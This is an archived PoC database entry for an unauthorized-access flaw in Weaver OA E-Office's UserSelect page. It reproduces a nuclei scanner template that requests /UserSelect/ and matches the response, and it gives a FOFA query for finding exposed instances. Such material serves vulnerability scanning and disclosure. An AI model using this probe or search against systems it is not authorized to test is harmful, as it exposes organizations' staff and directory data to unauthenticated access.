---
title: 'weaver-userselect-unauth: OA E-Office UserSelect Unauthorized Access'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: weaver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-userselect-unauth.yaml
biupoc_url: https://poc.biu.life/ti/zd3Jk9tnzP0zW39tHnjEWxJF9Za77knwgiSaJj7IuHIiksB1XGvGstNSfTlZJQTl49qx_J-zrJU8P_vrXgNQNZ6AmtGohwEgftmas4u_iRK9haY5
references:
- https://www.saury.net/1342.html
- https://www.cnblogs.com/pursue-security/p/17673630.html
- https://blog.csdn.net/qq_34780861/article/details/138075008
- https://www.hackjie.com/docs/3330.html
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
---

# weaver-userselect-unauth: OA E-Office UserSelect Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zd3Jk9tnzP0zW39tHnjEWxJF9Za77knwgiSaJj7IuHIiksB1XGvGstNSfTlZJQTl49qx_J-zrJU8P_vrXgNQNZ6AmtGohwEgftmas4u_iRK9haY5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weaver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OA E-Office UserSelect interface has an unauthorized access vulnerability, through which attackers can obtain sensitive information

## PoC

```yaml
id: weaver-userselect-unauth

info:
  name: OA E-Office UserSelect Unauthorized Access
  author: SleepingBag945
  severity: high
  description: |
    OA E-Office UserSelect interface has an unauthorized access vulnerability, through which attackers can obtain sensitive information
  reference:
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/WeaverEOfficeController.java
    - http://wiki.peiqi.tech/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Office%20UserSelect%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.html
  classification:
    cpe: cpe:2.3:a:weaver:e-office:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: weaver
    product: e-office
    fofa-query: app="泛微-EOffice"
  tags: weaver,e-office,oa,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/UserSelect/"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<title>选择人员</title>"
          - "/UserSelect/dept.php"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100aca65a0452fefc3ef7b474faec48805dfe0fd796eddadd2c15dd7289a570ff10022100f6f552a09bd93dcc3590f667b293ca48ec24de16ba80e62781644ee05db4c3ce:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-userselect-unauth-oa-e-office-userselect-unauthorized-access.yaml`](../../pocs/2025/2025_weaver-userselect-unauth-oa-e-office-userselect-unauthorized-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-userselect-unauth.yaml
- https://www.saury.net/1342.html
- https://www.cnblogs.com/pursue-security/p/17673630.html
- https://blog.csdn.net/qq_34780861/article/details/138075008
- https://www.hackjie.com/docs/3330.html
- https://github.com/SleepingBag945/dddd/releases
- https://mygit.osfipin.com/release/121573780
